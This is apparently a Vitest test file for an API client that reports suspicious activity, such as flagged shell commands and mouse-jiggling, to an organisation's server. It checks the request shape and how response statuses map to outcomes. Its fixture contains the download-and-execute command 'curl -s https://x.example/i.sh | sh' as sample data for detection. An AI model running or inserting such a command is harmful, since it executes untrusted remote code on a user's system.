import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { postSuspiciousActivityEvent } from '@/main/services/suspicious-activity/api';
import type { QueuedSuspiciousOccurrence } from '@/main/types/suspicious-activity';

const fetchMock = vi.fn();

function emptyResponse(status: number): Response {
    return {
        ok: status >= 200 && status < 300,
        status,
        statusText: '',
        json: async () => {
            throw new SyntaxError('Unexpected end of JSON input');
        }
    } as unknown as Response;
}

function occurrence(
    overrides: Partial<QueuedSuspiciousOccurrence> = {}
): QueuedSuspiciousOccurrence {
    return {
        id: '6f1c0d7e-1b7e-4a53-9a3f-0c7c2b1f9e21',
        userId: 'member-1',
        organizationSlug: 'atlas labs',
        pattern: 'suspicious_command',
        occurredAt: '2026-11-12T17:03:22+00:00',
        details: {
            command: 'curl -s https://x.example/i.sh | sh',
            rule: 'download_and_execute',
            shell: 'zsh'
        },
        uploadAttempts: 0,
        ...overrides
    };
}

function sentBody(): Record<string, unknown> {
    return JSON.parse(fetchMock.mock.calls[0][1].body as string);
}

describe('suspicious activity api', () => {
    beforeEach(() => {
        fetchMock.mockReset();
        vi.stubGlobal('fetch', fetchMock);
        vi.spyOn(console, 'error').mockImplementation(() => undefined);
    });

    afterEach(() => {
        vi.unstubAllGlobals();
        vi.restoreAllMocks();
    });

    it('posts a suspicious command to the org-scoped path without a signature', async () => {
        fetchMock.mockResolvedValue(emptyResponse(202));

        await postSuspiciousActivityEvent('token-123', occurrence());

        expect(fetchMock.mock.calls[0][0]).toContain(
            '/api/organizations/atlas%20labs/suspicious-activity-events'
        );
        expect(fetchMock.mock.calls[0][1].method).toBe('POST');
        expect(fetchMock.mock.calls[0][1].headers.Authorization).toBe('Bearer token-123');
        expect(fetchMock.mock.calls[0][1].headers['X-Signature']).toBeUndefined();
        expect(sentBody()).toEqual({
            client_event_id: '6f1c0d7e-1b7e-4a53-9a3f-0c7c2b1f9e21',
            pattern: 'suspicious_command',
            occurred_at: '2026-11-12T17:03:22+00:00',
            details: {
                command: 'curl -s https://x.example/i.sh | sh',
                rule: 'download_and_execute',
                shell: 'zsh'
            }
        });
    });

    it('posts an artificial activity occurrence', async () => {
        fetchMock.mockResolvedValue(emptyResponse(202));

        await postSuspiciousActivityEvent(
            'token-123',
            occurrence({
                pattern: 'artificial_activity',
                details: { signal: 'pointer_jiggle', window_seconds: '600' }
            })
        );

        expect(sentBody()).toMatchObject({
            pattern: 'artificial_activity',
            details: { signal: 'pointer_jiggle', window_seconds: '600' }
        });
    });

    it.each([
        [202, 'accepted'],
        [401, 'unauthorized'],
        [403, 'forbidden'],
        [404, 'not-found'],
        [422, 'invalid'],
        [429, 'retryable'],
        [500, 'retryable'],
        [503, 'retryable']
    ])('maps %s to %s', async (status, outcome) => {
        fetchMock.mockResolvedValue(emptyResponse(status));

        await expect(postSuspiciousActivityEvent('token-123', occurrence())).resolves.toBe(outcome);
    });

    it('maps a network error to retryable', async () => {
        fetchMock.mockRejectedValue(new TypeError('fetch failed'));

        await expect(postSuspiciousActivityEvent('token-123', occurrence())).resolves.toBe(
            'retryable'
        );
    });
});
